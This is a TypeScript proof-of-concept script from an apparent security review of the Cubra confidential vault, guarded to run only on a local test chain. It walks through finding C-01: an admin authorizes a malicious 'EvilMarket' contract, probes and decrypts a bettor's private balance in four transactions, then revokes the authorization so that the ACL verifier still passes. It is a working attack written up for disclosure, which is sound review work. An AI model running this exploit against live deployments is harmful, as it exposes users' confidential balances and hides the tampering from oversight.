// FINDINGS C-01, live: on a LOCAL node only (refuses any chain but 31337), the vault owner authorizes a contract
// (contracts/test/challenge/EvilMarket.sol, compiled by `npm test` in contracts/) as a market, learns bettor #2's
// exact vault balance in 4 transactions, decrypts it with the normal SDK flow, then de-authorizes the contract.
// Afterwards run `npm run verify:acl -- --port <same port>`: it still reports every check OK (FINDINGS M-04).
//
//   cd services && npx tsx ../review/challenge/scripts/admin-attack-local.mts --port <port of a local Cubra stack>
//
// Uses Hardhat's public test accounts (#0 admin, #2 bettor with a vault balance).
import { readFileSync } from 'node:fs';
import { getNetwork, loadAddresses, publicClientFor, walletClientFor, localAccount, sdkFor } from '../../../services/lib/network.ts';
import { send } from '../../../services/lib/tx.ts';

const net = getNetwork('local');
const pub = publicClientFor(net);
if ((await pub.getChainId()) !== 31337) throw new Error('local only');
const addrs = loadAddresses(net);
const evilArt = JSON.parse(readFileSync(new URL('../../../contracts/artifacts/test/challenge/EvilMarket.sol/EvilMarket.json', import.meta.url), 'utf8'));
const vaultAbi = JSON.parse(readFileSync(new URL('../../../contracts/exports/abi/CubraVault.json', import.meta.url), 'utf8'));

const admin = localAccount(0);
const victim = localAccount(2);
const adminWallet = walletClientFor(net, admin);
const victimWallet = walletClientFor(net, victim);
const adminS = { publicClient: pub, walletClient: adminWallet, account: admin };

// A fresh stack: give the victim a private balance first (mint, shield, deposit 12.345678), the normal way.
if (((await pub.readContract({ address: addrs.vault, abi: vaultAbi, functionName: 'balanceOf', args: [victim.address] })) as string) === `0x${'0'.repeat(64)}`) {
  const sdk = await sdkFor(net, pub, victimWallet);
  const victimS = { publicClient: pub, walletClient: victimWallet, account: victim };
  await send(victimS, { address: addrs.USDC, abi: [{ type: 'function', name: 'mint', stateMutability: 'nonpayable', inputs: [{ name: 'to', type: 'address' }, { name: 'amount', type: 'uint256' }], outputs: [] }], functionName: 'mint', args: [victim.address, 20_000_000n] });
  await sdk.createWrappedToken(addrs.cUSDC).shield(20_000_000n);
  await sdk.createToken(addrs.cUSDC).confidentialTransferAndCall(addrs.vault, 12_345_678n, '0x');
  sdk.terminate();
  console.log('bettor #2 had no Cubra balance: shielded and deposited a private amount');
}

const hash = await adminWallet.deployContract({ abi: evilArt.abi, bytecode: evilArt.bytecode, args: [addrs.vault, admin.address], account: admin, chain: adminWallet.chain });
const evil = (await pub.waitForTransactionReceipt({ hash })).contractAddress!;
console.log(`admin deployed EvilMarket at ${evil}`);
await send(adminS, { address: addrs.vault, abi: vaultAbi, functionName: 'setMarket', args: [evil, true] });
console.log('admin: vault.setMarket(EvilMarket, true)');
const t0 = Date.now();
for (const from of [31, 23, 15, 7]) await send(adminS, { address: evil, abi: evilArt.abi, functionName: 'probe', args: [victim.address, from, 8] });
await send(adminS, { address: evil, abi: evilArt.abi, functionName: 'reveal', args: [victim.address] });
console.log(`probed 32 bits in 4 transactions + 1 reveal (${Date.now() - t0} ms)`);

const learnedHandle = (await pub.readContract({ address: evil, abi: evilArt.abi, functionName: 'learned', args: [victim.address] })) as `0x${string}`;
const adminSdk = await sdkFor(net, pub, adminWallet);
const learned = Object.values(await adminSdk.decryption.decryptValues([{ encryptedValue: learnedHandle, contractAddress: evil }]))[0];
const victimSdk = await sdkFor(net, pub, victimWallet);
const balHandle = (await pub.readContract({ address: addrs.vault, abi: vaultAbi, functionName: 'balanceOf', args: [victim.address] })) as `0x${string}`;
const truth = Object.values(await victimSdk.decryption.decryptValues([{ encryptedValue: balHandle, contractAddress: addrs.vault }]))[0];
console.log(`admin decrypted bettor #2's vault balance: ${String(learned)} (bettor #2's own decryption: ${String(truth)}) -> ${learned === truth ? 'EXACT MATCH' : 'mismatch'}`);
adminSdk.terminate();
victimSdk.terminate();
// Undo the authorization so the node is back to the honest configuration (the leak already happened).
await send(adminS, { address: addrs.vault, abi: vaultAbi, functionName: 'setMarket', args: [evil, false] });
console.log('admin: vault.setMarket(EvilMarket, false) (traces left: MarketAuthorized x2, one ACL Allowed event)');
process.exit(learned === truth ? 0 : 1);
